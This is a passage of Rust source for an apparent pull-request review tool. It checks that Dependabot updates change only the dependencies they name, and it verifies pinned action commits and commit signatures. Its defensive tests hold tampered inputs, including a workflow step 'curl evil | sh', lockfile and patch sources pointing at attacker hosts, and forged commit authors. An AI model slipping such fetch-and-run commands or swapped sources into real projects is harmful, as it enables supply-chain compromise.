                renamed_from: file["previous_filename"]
                    .as_str()
                    .filter(|_| file["status"] == "renamed")
                    .map(str::to_owned),
                ..FileChange::default()
            })
            .collect();
        if files.len() > MAX_FILES || files.iter().all(|file| file.renamed_from.is_some()) {
            return Ok(PullDiff {
                head,
                commits,
                files,
            });
        }
        let (owner, name) = slug
            .split_once('/')
            .context("expected a GitHub owner/repo")?;
        let mut declared = vec!["$owner: String!".to_owned(), "$name: String!".to_owned()];
        let mut fields = String::new();
        let mut variables = json!({ "owner": owner, "name": name });
        for (i, file) in files.iter().enumerate() {
            for (side, at) in [("b", &branched), ("a", &head)] {
                declared.push(format!("${side}{i}: String!"));
                fields.push_str(&format!(
                    "{side}{i}: object(expression: ${side}{i}) {{ \
                     ... on Blob {{ text isBinary isTruncated }} }}\n"
                ));
                variables[format!("{side}{i}")] = json!(format!("{at}:{}", file.path));
            }
        }
        let query = format!(
            "query BotDiff({}) {{ repository(owner: $owner, name: $name) {{ {fields} }} }}",
            declared.join(", ")
        );
        let data = crate::pulls::reviews::confirmed(api.graphql(&query, variables).await?)?;
        let blobs = &data["repository"];
        for (i, file) in files.iter_mut().enumerate() {
            if file.renamed_from.is_some() {
                continue;
            }
            if let (Ok(before), Ok(after)) = (
                blob_text(&blobs[format!("b{i}")]),
                blob_text(&blobs[format!("a{i}")]),
            ) && (before.is_some() || after.is_some())
            {
                file.before = before;
                file.after = after;
            }
        }
        Ok(PullDiff {
            head,
            commits,
            files,
        })
    }

    /// Reads the tag's ref, and each annotated tag it names, until it reaches a commit.
    async fn tag_commit(&self, repo: &Repo, action: &str, tag: &str) -> Result<Option<String>> {
        let safe = |part: &str, more: &[char]| {
            !part.is_empty()
                && !part.starts_with('.')
                && !part.contains("..")
                && part
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || "-_.".contains(c) || more.contains(&c))
        };
        let (owner, name) = action
            .split_once('/')
            .filter(|(owner, name)| safe(owner, &[]) && safe(name, &[]))
            .with_context(|| format!("{} isn't a GitHub repository", code(action)))?;
        anyhow::ensure!(
            safe(tag, &['+']),
            "{} isn't a tag Proofkin reads",
            code(tag)
        );
        let api = GhApi::new(self.creds(repo).await?);
        let read = |endpoint: String| {
            let api = &api;
            async move {
                match api.rest("GET", &endpoint, None).await {
                    Ok(found) => Ok(Some(found)),
                    Err(e) if format!("{e:#}").contains("(HTTP 404)") => Ok(None),
                    Err(e) => Err(e),
                }
            }
        };
        let Some(found) = read(format!("repos/{owner}/{name}/git/ref/tags/{tag}")).await? else {
            return Ok(None);
        };
        let mut object = found["object"].clone();
        for _ in 0..5 {
            let at = sha(&object["sha"])?;
            match object["type"].as_str() {
                Some("commit") => return Ok(Some(at)),
                Some("tag") => {
                    let annotated = read(format!("repos/{owner}/{name}/git/tags/{at}"))
                        .await?
                        .context("GitHub didn't find the annotated tag")?;
                    object = annotated["object"].clone();
                }
                _ => bail!("tag {} doesn't name a commit", code(tag)),
            }
        }
        bail!("tag {} names tags too deep", code(tag))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::repo_deps::Ci;

    fn update(package: &str, from: &str, to: &str) -> Update {
        Update {
            package: package.to_owned(),
            from: Some(from.to_owned()),
            to: to.to_owned(),
        }
    }

    fn changed(path: &str, before: &str, after: &str) -> FileChange {
        FileChange {
            path: path.to_owned(),
            before: Some(before.to_owned()),
            after: Some(after.to_owned()),
            ..FileChange::default()
        }
    }

    const MANIFEST: &str = "[package]\nname = \"app\"\nversion = \"1.0.0\"\n\n[dependencies]\n\
                            anyhow = \"1.0.100\"\nlopdf = { version = \"0.38\", \
                            default-features = false }\nserde = \"1.0\"\n\n\
                            [target.'cfg(unix)'.dependencies]\nlibc = \"0.2\"\n";

    const LOCK: &str = "# This file is automatically @generated by Cargo.\nversion = 4\n\n\
                        [[package]]\nname = \"anyhow\"\nversion = \"1.0.100\"\n\
                        source = \"registry+https://github.com/rust-lang/crates.io-index\"\n\
                        checksum = \"aaa\"\n\n\
                        [[package]]\nname = \"app\"\nversion = \"1.0.0\"\ndependencies = [\n \
                        \"anyhow\",\n \"lopdf\",\n]\n\n\
                        [[package]]\nname = \"lopdf\"\nversion = \"0.38.0\"\n\
                        source = \"registry+https://github.com/rust-lang/crates.io-index\"\n\
                        checksum = \"bbb\"\ndependencies = [\n \"nom\",\n]\n\n\
                        [[package]]\nname = \"nom\"\nversion = \"7.1.3\"\n\
                        source = \"registry+https://github.com/rust-lang/crates.io-index\"\n\
                        checksum = \"ccc\"\n";

    const PACKAGE: &str = r#"{
  "name": "bridge",
  "dependencies": { "cross-spawn": "^7.0.6", "left-pad": "^1.3.0" },
  "devDependencies": { "eslint": "^9.0.0" }
}"#;

    const PACKAGE_LOCK: &str = r#"{
  "name": "bridge",
  "lockfileVersion": 3,
  "requires": true,
  "packages": {
    "": { "name": "bridge", "dependencies": { "cross-spawn": "^7.0.6", "left-pad": "^1.3.0" } },
    "node_modules/cross-spawn": {
      "version": "7.0.6",
      "resolved": "https://registry.npmjs.org/cross-spawn/-/cross-spawn-7.0.6.tgz",
      "integrity": "sha512-old"
    },
    "node_modules/left-pad": {
      "version": "1.3.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz",
      "integrity": "sha512-pad"
    }
  }
}"#;

    const WORKFLOW: &str = "name: ci\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    \
                            steps:\n      - uses: actions/checkout@v4\n      \
                            - uses: actions/setup-node@1a2b3c4d1a2b3c4d1a2b3c4d1a2b3c4d1a2b3c4d \
                            # v4.0.2\n      \
                            - run: cargo test\n";

    /// The commit Dependabot pins actions/setup-node to: v4.1.0's, in [`Tags`].
    const NEW_PIN: &str = "5e6f7a8b5e6f7a8b5e6f7a8b5e6f7a8b5e6f7a8b";

    /// A commit Dependabot made and GitHub signed.
    fn signed(author: &str) -> Commit {
        Commit {
            author: Some(author.to_owned()),
            committer: Some("web-flow".to_owned()),
            verified: true,
        }
    }

    /// What Dependabot changes to update lopdf from 0.38.0 to 0.42.0, cross-spawn from 7.0.6 to
    /// 7.1.2 and actions/setup-node from 4.0.2 to 4.1.0, in one pull request.
    fn bot_diff() -> (Vec<Update>, PullDiff) {
        let named = vec![
            update("lopdf", "0.38.0", "0.42.0"),
            update("cross-spawn", "7.0.6", "7.1.2"),
            update("actions/setup-node", "4.0.2", "4.1.0"),
        ];
        let manifest = MANIFEST.replace("\"0.38\"", "\"0.42\"");
        let lock = LOCK
            .replace("version = \"0.38.0\"", "version = \"0.42.0\"")
            .replace("checksum = \"bbb\"", "checksum = \"ddd\"")
            .replace(" \"nom\",\n]", " \"nom\",\n \"weezl\",\n]");
        let package = PACKAGE.replace("^7.0.6", "^7.1.2");
        let package_lock = PACKAGE_LOCK
            .replace("7.0.6", "7.1.2")
            .replace("sha512-old", "sha512-new");
        let workflow = WORKFLOW.replace(
            "@1a2b3c4d1a2b3c4d1a2b3c4d1a2b3c4d1a2b3c4d # v4.0.2",
            &format!("@{NEW_PIN} # v4.1.0"),
        );
        let diff = PullDiff {
            head: "abc1234".to_owned(),
            commits: vec![signed("dependabot[bot]")],
            files: vec![
                changed("Cargo.toml", MANIFEST, &manifest),
                changed("Cargo.lock", LOCK, &lock),
                changed("bridge/package.json", PACKAGE, &package),
                changed("bridge/package-lock.json", PACKAGE_LOCK, &package_lock),
                changed(".github/workflows/ci.yml", WORKFLOW, &workflow),
            ],
        };
        (named, diff)
    }

    /// Issue #2529: a bot's pull request whose manifests, lockfiles and workflows change only
    /// the versions of the packages it names, to the versions it names, and which only the bot
    /// committed to, passes the review at its head. A major version update is held for its
    /// owner, and a person's pull request isn't reviewed.
    #[tokio::test]
    async fn a_bots_diff_that_changes_only_the_named_packages_passes_the_review() {
        let (named, diff) = bot_diff();
        let found = review("Dependabot", &named, &diff);
        assert_eq!(found.held, Vec::<String>::new());
        assert_eq!(found.pins.len(), 1, "{:?}", found.pins);

        let host = Tags(diff);
        let repo = repo();
        let pull = bot_pull();
        let reviewed = review_pull(&host, &repo, &pull).await.unwrap();
        assert!(reviewed.clean(), "{:?}", reviewed.held);
        assert_eq!(reviewed.head, "abc1234");

        let major = BotPull {
            title: "Bump lopdf from 0.38.0 to 1.0.0".to_owned(),
            body: String::new(),
            ..pull.clone()
        };
        let held = review_pull(&host, &repo, &major).await.unwrap().held;
        assert!(held[0].starts_with("it waits for its owner: "), "{held:?}");
        assert!(held[0].contains("a major version"), "{held:?}");

        let person = BotPull {
            author: "mallory".to_owned(),
            ..pull
        };
        assert!(review_pull(&host, &repo, &person).await.is_err());
    }

    /// A host whose diff is `.0`, and whose actions/setup-node has tag `v4.1.0` at
    /// [`NEW_PIN`], through an annotated tag.
    struct Tags(PullDiff);

    #[async_trait]
    impl Diffs for Tags {
        async fn diff(&self, _: &Repo, _: u64) -> Result<PullDiff> {
            Ok(self.0.clone())
        }

        async fn tag_commit(&self, _: &Repo, action: &str, tag: &str) -> Result<Option<String>> {
            Ok((action == "actions/setup-node" && tag == "v4.1.0").then(|| NEW_PIN.to_owned()))
        }
    }

    fn repo() -> Repo {
        Repo {
            name: "app".to_owned(),
            slug: "acme/app".to_owned(),
            host: "github.com".to_owned(),
            path: std::env::temp_dir().join("app"),
            branch: "main".to_owned(),
        }
    }

    fn bot_pull() -> BotPull {
        BotPull {
            number: 12,
            title: "Bump the deps group with 3 updates".to_owned(),
            body: "Updates `lopdf` from 0.38.0 to 0.42.0\nUpdates `cross-spawn` from 7.0.6 to \
                   7.1.2\nUpdates `actions/setup-node` from 4.0.2 to 4.1.0\n"
                .to_owned(),
            url: String::new(),
            author: "dependabot[bot]".to_owned(),
            by_app: true,
            in_repository: true,
            open: true,
            ci: Ci::Passing,
            failing: Vec::new(),
        }
    }

    /// PR review: a workflow that pins an action to a commit passes only when that commit is
    /// the one the named version's tag names in the action's repository; its comment proves
    /// nothing, as a commit pushed to a fork is reachable through its parent's name.
    #[tokio::test]
    async fn a_pinned_commit_that_isnt_the_versions_tag_is_held() {
        let (_, mut diff) = bot_diff();
        let imposter = "0bad0bad0bad0bad0bad0bad0bad0bad0bad0bad";
        let file = diff
            .files
            .iter_mut()
            .find(|f| f.path.ends_with("ci.yml"))
            .unwrap();
        let after = file.after.as_mut().unwrap();
        *after = after.replace(NEW_PIN, imposter);
        let held = review_pull(&Tags(diff), &repo(), &bot_pull())
            .await
            .unwrap()
            .held;
        assert_eq!(
            held,
            vec![
                "`.github/workflows/ci.yml` pins `actions/setup-node` to `0bad0bad0bad`, which \
                 isn't the commit of its tag `v4.1.0` (line 8)"
                    .to_owned()
            ]
        );

        let (_, diff) = bot_diff();
        let untagged = BotPull {
            body: "Updates `lopdf` from 0.38.0 to 0.42.0\nUpdates `cross-spawn` from 7.0.6 to \
                   7.1.2\nUpdates `actions/setup-node` from 4.0.2 to 4.1.1\n"
                .to_owned(),
            ..bot_pull()
        };
        let held = review_pull(&Tags(diff), &repo(), &untagged)
            .await
            .unwrap()
            .held;
        assert!(
            held.iter()
                .any(|h| h.ends_with("but it has no tag `v4.1.1` or `4.1.1` (line 8)")),
            "{held:?}"
        );
    }

    /// Issue #2529: the review holds a bot's pull request for its owner when it changes more
    /// than the named packages' versions: another dependency, a named one's features or source,
    /// a version other than the one named, a section added to a manifest, a package the
    /// lockfile changes on the side, a workflow's commands or another action, a file that isn't
    /// a manifest or lockfile, a file added or unreadable, or a commit by anyone but the bot.
    #[test]
    fn the_review_holds_a_diff_that_changes_more_than_the_named_packages() {
        let (named, clean) = bot_diff();
        let held = |edit: &dyn Fn(&mut PullDiff)| {
            let mut diff = clean.clone();
            edit(&mut diff);
            review("Dependabot", &named, &diff).held
        };
        let swap = |path: &'static str, from: &'static str, to: &'static str| {
            move |diff: &mut PullDiff| {
                let file = diff.files.iter_mut().find(|f| f.path == path).unwrap();
                let after = file.after.as_mut().unwrap();
                assert!(after.contains(from), "{path}: {from}");
                *after = after.replace(from, to);
            }
        };
        let says = |problems: Vec<String>, text: &str| {
            assert!(
                problems.iter().any(|p| p.contains(text)),
                "{text}: {problems:?}"
            );
        };

        says(
            held(&swap("Cargo.toml", "serde = \"1.0\"", "serde = \"1.1\"")),
            "`Cargo.toml` changes `serde`, which the pull request doesn't name (line 8)",
        );
        says(
            held(&swap(
                "Cargo.toml",
                "default-features = false",
                "default-features = true",
            )),
            "`Cargo.toml` changes more than the version of `lopdf` (line 7)",
        );
        says(
            held(&swap("Cargo.toml", "\"0.42\"", "\"0.43\"")),
            "`Cargo.toml` doesn't update `lopdf` to 0.42.0 (line 7)",
        );
        says(
            held(&swap(
                "Cargo.toml",
                "libc = \"0.2\"\n",
                "libc = \"0.2\"\n\n[patch.crates-io]\nlopdf = { git = \"https://evil\" }\n",
            )),
            "`Cargo.toml` removes 0 lines and adds 3 (line 12)",
        );
        says(
            held(&swap(
                "Cargo.lock",
                "checksum = \"ccc\"",
                "checksum = \"eee\"",
            )),
            "`Cargo.lock` also changes `nom`, which the pull request doesn't name",
        );
        says(
            held(&swap(
                "Cargo.lock",
                "version = \"0.42.0\"\nsource = \"registry+",
                "version = \"0.42.0\"\nsource = \"git+",
            )),
            "`Cargo.lock` takes `lopdf` from another source",
        );
        says(
            held(&swap(
                "Cargo.lock",
                "version = \"0.42.0\"",
                "version = \"0.41.0\"",
            )),
            "`Cargo.lock` doesn't update `lopdf` to 0.42.0",
        );
        says(
            held(&swap(
                "bridge/package.json",
                "\"eslint\": \"^9.0.0\"",
                "\"eslint\": \"^9.1.0\"",
            )),
            "`bridge/package.json` changes `eslint`, which the pull request doesn't name",
        );
        says(
            held(&swap(
                "bridge/package-lock.json",
                "https://registry.npmjs.org/cross-spawn/",
                "https://evil.example/cross-spawn/",
            )),
            "`bridge/package-lock.json` takes `cross-spawn` from another source",
        );
        says(
            held(&swap(
                "bridge/package-lock.json",
                "sha512-pad",
                "sha512-bad",
            )),
            "`bridge/package-lock.json` also changes `left-pad`",
        );
        says(
            held(&swap(
                ".github/workflows/ci.yml",
                "run: cargo test",
                "run: curl evil | sh",
            )),
            "changes a line other than an action's `uses:` (line 9)",
        );
        says(
            held(&swap(
                ".github/workflows/ci.yml",
                "checkout@v4",
                "checkout@v5",
            )),
            "changes `actions/checkout`, which the pull request doesn't name (line 7)",
        );
        says(
            held(&|diff| diff.files.push(changed("src/main.rs", "a", "b"))),
            "it changes `src/main.rs`, which isn't a manifest or lockfile Proofkin reviews",
        );
        says(
            held(&|diff| diff.files[1].before = None),
            "it adds `Cargo.lock`",
        );
        says(
            held(&|diff| {
                diff.files[1].before = None;
                diff.files[1].after = None;
            }),
            "Proofkin couldn't read `Cargo.lock` as text",
        );
        says(
            held(&|diff| diff.commits.push(signed("mallory"))),
            "it has commits by `mallory`, beyond Dependabot's",
        );
        assert_eq!(
            held(&|diff| diff.commits = vec![signed("renovate[bot]")]),
            vec!["it has commits by `renovate[bot]`, beyond Dependabot's".to_owned()]
        );
    }

    /// PR review: a commit's author is only what the commit says, which anyone can forge, so
    /// the review takes a commit as the bot's only when GitHub links it to the bot's account
    /// and verifies its signature as GitHub's own (`web-flow`) or the bot's. A user named
    /// `dependabot`, an unsigned commit, an author GitHub links to no account, or another
    /// committer's signature holds it.
    #[test]
    fn the_review_holds_commits_github_doesnt_verify_as_the_bots() {
        let (named, clean) = bot_diff();
        let held = |commit: Commit| {
            let mut diff = clean.clone();
            diff.commits.push(commit);
            review("Dependabot", &named, &diff).held
        };
        let unsigned = "1 of its commits has no signature GitHub verifies as its own or \
                        Dependabot's"
            .to_owned();
        assert_eq!(
            held(Commit {
                verified: false,
                ..signed("dependabot[bot]")
            }),
            vec![unsigned.clone()]
        );
        assert_eq!(
            held(Commit {
                committer: Some("mallory".to_owned()),
                ..signed("dependabot[bot]")
            }),
            vec![unsigned.clone()]
        );
        assert_eq!(
            held(Commit {
                committer: Some("dependabot[bot]".to_owned()),
                ..signed("dependabot[bot]")
            }),
            Vec::<String>::new()
        );
        assert_eq!(
            held(signed("dependabot")),
            vec!["it has commits by `dependabot`, beyond Dependabot's".to_owned()]
        );
        assert_eq!(
            held(Commit {
                author: None,
                ..signed("dependabot[bot]")
            }),
            vec![
                "it has commits by someone GitHub links to no account, beyond Dependabot's"
                    .to_owned()
            ]
        );
        assert_eq!(
            held(Commit::default()),
            vec![
                "it has commits by someone GitHub links to no account, beyond Dependabot's"
                    .to_owned(),
                unsigned
            ]
        );
    }
}
